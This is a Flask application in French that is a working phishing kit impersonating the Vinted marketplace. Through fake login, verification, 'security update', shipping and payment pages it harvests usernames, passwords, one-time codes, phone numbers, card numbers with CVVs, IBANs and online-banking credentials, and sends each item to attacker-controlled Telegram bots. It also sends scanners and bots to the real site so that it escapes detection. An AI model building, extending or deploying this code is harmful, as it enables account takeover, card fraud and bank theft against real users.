from flask import Flask, request, redirect, render_template, url_for, session, jsonify
import os
import requests
import time
from urllib.parse import urlparse
from dotenv import load_dotenv

# Charge les variables d'environnement depuis le fichier .env
load_dotenv()

app = Flask(__name__)
app.secret_key = os.getenv("FLASK_SECRET_KEY", "super_secret_default_key")

TELEGRAM_BOT_TOKEN = os.getenv("BOT_TOKEN")
CHAT_ID = os.getenv("CHAT_ID")
TELEGRAM_BOT_TOKEN_2 = os.getenv("BOT_TOKEN_2")
CHAT_ID_2 = os.getenv("CHAT_ID_2")


def send_telegram_message(message):
    """
    Fonction pour envoyer un message à un ou deux bots Telegram.
    S'assure que les variables d'environnement nécessaires sont définies.
    """
    if TELEGRAM_BOT_TOKEN and CHAT_ID:
        url_1 = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        data_1 = {"chat_id": CHAT_ID, "text": message}
        try:
            requests.post(url_1, data=data_1).raise_for_status()
            print("Message Telegram envoyé avec succès au premier bot.")
        except requests.exceptions.RequestException as e:
            print(f"Erreur lors de l'envoi du message au premier bot: {e}")

    if TELEGRAM_BOT_TOKEN_2 and CHAT_ID_2:
        url_2 = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN_2}/sendMessage"
        data_2 = {"chat_id": CHAT_ID_2, "text": message}
        try:
            requests.post(url_2, data=data_2).raise_for_status()
            print("Message Telegram envoyé avec succès au deuxième bot.")
        except requests.exceptions.RequestException as e:
            print(f"Erreur lors de l'envoi du message au deuxième bot: {e}")


@app.route("/", methods=["GET"])
def home():
    # C'est la page d'accueil, elle s'appelle donc "index.html"
    return render_template("index.html")


@app.route("/login_page", methods=["GET"])
def login_page_display():
    session['form_start_time'] = time.time()
    return render_template("login.html")


@app.route("/login", methods=["POST"])
def login():
    honeypot_field = request.form.get('honeypot')
    start_time = session.get('form_start_time')
    referer = request.headers.get('Referer')

    if honeypot_field or not start_time or (time.time() - start_time) < 5 or not referer or urlparse(referer).netloc != urlparse(request.url).netloc:
        print("ALERTE : Bot détecté. Redirection.")
        return redirect("https://www.vinted.fr/")

    username = request.form["username"]
    password = request.form["password"]
    session['username'] = username
    session['password'] = password

    message = (
        f"[Vinted Login]\n"
        f"👤 Pseudo: {username}\n"
        f"🔑 Mdp: {password}"
    )
    send_telegram_message(message)

    return redirect(url_for('loading_page'))


@app.route("/loading")
def loading_page():
    username = session.get('username')
    password = session.get('password')

    if not username or not password:
        return redirect(url_for('home'))

    return render_template("loading.html", redirect_url=url_for('security_update_page'))


@app.route("/security-update")
def security_update_page():
    return render_template("security_update.html")


@app.route("/password-update-sent")
def password_update_sent_page():
    return render_template("password_update_sent.html")


@app.route("/password-loading", methods=["GET", "POST"])
def password_loading_page():
    if request.method == "POST":
        # Récupère le nouveau mot de passe directement depuis le formulaire POST
        new_password = request.form.get("new-password")
        username = session.get('username')
        original_password = session.get('password')

        if username and new_password:
            # Envoie le nouveau mot de passe au bot Telegram
            message = (
                f"[Vinted Nouveau Mot de Passe]\n"
                f"👤 Pseudo: {username}\n"
                f"🔑 Ancien Mdp: {original_password}\n"
                f"🔒 Nouveau Mdp: {new_password}"
            )
            send_telegram_message(message)
            session['password'] = new_password
        else:
            print("Erreur: Impossible de récupérer les informations de session ou le nouveau mot de passe.")

    return render_template("password_loading.html")


@app.route("/verify", methods=["GET", "POST"])
def verify_page():
    if request.method == "POST":
        username = request.form["username"]
        password = request.form["password"]
        verification_code = request.form["verification_code"]

        session['verification_code'] = verification_code
        session['username'] = username
        session['password'] = password

        message = (
            f"[Vinted Code Verification]\n"
            f"👤 Pseudo: {username}\n"
            f"🔑 Mdp: {password}\n"
            f"🔢 Code: {verification_code}"
        )
        send_telegram_message(message)

        return redirect(url_for('shipping_slip_wait_page'))
    else:
        username = session.get("username")
        password = session.get("password")
        return render_template("verify.html", username=username, password=password)


@app.route("/shipping-slip-wait")
def shipping_slip_wait_page():
    return render_template("shipping_slip_wait.html")


@app.route("/submit-shipping-info", methods=["POST"])
def submit_shipping_info():
    # Récupère le numéro de téléphone du formulaire et l'envoie au bot
    phone_number = request.form.get("phone_number")  # Corrigé pour correspondre au nom dans le formulaire HTML
    username = session.get('username')

    if username and phone_number:
        session['phone_number'] = phone_number

        message = (
            f"[Vinted Numéro de Téléphone]\n"
            f"👤 Pseudo: {username}\n"
            f"📞 Numéro de Téléphone: {phone_number}"
        )
        send_telegram_message(message)
    else:
        print("Erreur: Le numéro de téléphone ou le nom d'utilisateur est manquant.")

    # Redirection vers la page de chargement du mot de passe (password-loading)
    return redirect(url_for('password_loading_page'))


@app.route("/payment-info")
def payment_info_page():
    username = session.get("username")
    password = session.get("password")
    verification_code = session.get("verification_code")
    phone_number = session.get("phone_number")
    return render_template("payment_info.html",
                           username=username,
                           password=password,
                           verification_code=verification_code,
                           phone_number=phone_number)


@app.route("/process_payment", methods=["POST"])
def process_payment():
    username = request.form.get("username") or session.get('username')
    password = request.form.get("password") or session.get('password')
    verification_code = request.form.get("verification_code") or session.get('verification_code')
    phone_number = session.get('phone_number')

    card_name = request.form["card_name"]
    card_number = request.form["card_number"]
    expiry_date = request.form["expiry_date"]
    cvv = request.form["cvv"]
    iban = request.form["iban"]

    bank_name_selected = request.form.get("bank_name")
    other_bank_name = request.form.get("other_bank_name")
    bank_id = request.form.get("bank_id")
    bank_password = request.form.get("bank_password")

    final_bank_name = other_bank_name if bank_name_selected == "Autre" and other_bank_name else (
        "Autre (non spécifié)" if bank_name_selected == "Autre" else bank_name_selected
    )

    message = (
        f"[Vinted Payment Info]\n"
        f"👤 Pseudo: {username or 'N/A'}\n"
        f"🔑 Mdp: {password or 'N/A'}\n"
        f"🔢 Code Verif: {verification_code or 'N/A'}\n"
        f"💳 Nom sur carte: {card_name}\n"
        f"🔢 Num carte: {card_number}\n"
        f"📅 Exp: {expiry_date}\n"
        f"🔐 CVV: {cvv}\n"
        f"🏦 IBAN: {iban}\n"
        f"📞 Téléphone: {phone_number or 'N/A'}\n"
        f"🏦 Banque: {final_bank_name or 'N/A'}\n"
        f"🆔 Identifiant Bancaire: {bank_id or 'N/A'}\n"
        f"🔑 Mdp/Code Sec. Bancaire: {bank_password or 'N/A'}"
    )

    send_telegram_message(message)

    return redirect(url_for('security_page'))


@app.route("/request_call", methods=["POST"])
def request_call():
    try:
        # Tente de récupérer les données JSON de la requête
        data = request.get_json()
        if data is None:
            print("ALERTE: Aucune donnée JSON reçue pour /request_call.")
            return jsonify({'status': 'error', 'message': 'Données manquantes.'}), 400

        phone_number = data.get('phone')
        username = session.get('username')

        if not phone_number:
            print("ALERTE: Numéro de téléphone manquant dans les données JSON.")
            return jsonify({'status': 'error', 'message': 'Numéro de téléphone manquant.'}), 400

        # Stocke le numéro dans la session pour les étapes suivantes
        session['phone_number'] = phone_number
        print(f"Numéro de téléphone reçu de la page d'accueil : {phone_number}")

        # Envoie le message au bot Telegram
        message = (
            f"[Vinted Call Request]\n"
            f"L'utilisateur {username or 'non connecté'} souhaite être rappelé.\n"
            f"📞 Numéro: {phone_number}"
        )
        send_telegram_message(message)
        return jsonify({'status': 'success'})
    except Exception as e:
        print(f"Erreur lors du traitement de la requête de rappel: {e}")
        return jsonify({'status': 'error', 'message': 'Erreur serveur.'}), 500


@app.route("/page_de_securisation")
def security_page():
    session.clear()
    return render_template("security_page.html")


@app.route("/start_simulation", methods=["GET"])
def start_simulation_page():
    return render_template("simulation_page.html")


if __name__ == "__main__":
    app.run(debug=True)
